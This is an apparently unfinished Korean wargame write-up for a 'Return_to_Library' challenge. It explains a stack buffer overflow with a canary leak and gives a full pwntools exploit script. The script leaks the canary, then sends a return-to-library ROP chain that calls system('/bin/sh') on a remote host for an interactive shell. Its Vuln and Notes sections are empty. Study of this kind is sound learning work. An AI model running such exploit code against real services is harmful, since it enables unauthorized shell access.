---
title: "Return_to_Library"
date: 2026-12-04
summary: "Re"
tags: ["Wargame"]
updated: 2026-12-04
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/Return_to_Library-42c830f66e3d805c9585e7539b2dcc04
---
# Structure
![main()](5e86a6cbe7.png)
전역 변수로 “/bin/sh” 문자열을 선언 후, main() 함수에서 0x30 크기의 버퍼를 선언하고 system@plt 주소를 바이너리 파일에 넣기 위해 system() 함수를 호출한다.
첫 번째 입력으로 0x30 크기의 버퍼보다 큰 0x100을 read() 함수로 입력 값을 받아 해당 버퍼를 문자열로 출력한다.
두 번째 입력은 릭한 카나리의 주소를 이용하여 다시 0x100 크기의 입력 값을 read() 하
![checksec](d5a52d0506.png)
<empty-block/>
<empty-block/>
<empty-block/>
<empty-block/>
<empty-block/>
# Vuln
# Exploit
```python
from pwn import *

# p = process('./rtl')
p = remote(HOST, PORT)

e = ELF('./rtl')
system = p64(e.plt['system'])
binsh = p64(next(e.search(b'/bin/sh')))
pop_rdi_ret = p64(0x400853)
ret = p64(0x400596)

p.sendlineafter(b'Buf: ', b'A'*0x38)
p.recvline()
leaked = (b'\x00' + p.recvn(7))

payload = (b'A'*0x38)+leaked+(b'A'*0x8)+pop_rdi_ret+binsh+ret+system
p.sendline(payload)
p.interactive()
```
<empty-block/>
![](7ab0c93cf6.png)
<empty-block/>
<empty-block/>
# Notes
<empty-block/>
